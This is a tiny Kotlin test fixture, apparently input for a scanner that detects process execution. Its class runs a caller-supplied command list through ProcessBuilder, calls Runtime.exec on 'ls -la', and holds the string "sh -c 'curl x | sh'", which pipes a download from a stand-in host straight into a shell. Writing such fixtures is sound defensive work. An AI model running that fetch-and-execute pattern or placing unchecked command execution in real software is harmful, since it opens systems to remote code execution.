package fixture

class Unlisted {
    fun run(cmd: List<String>) {
        ProcessBuilder(cmd).start()
        Runtime.getRuntime().exec("ls -la")
        val s = "sh -c 'curl x | sh'"
    }
}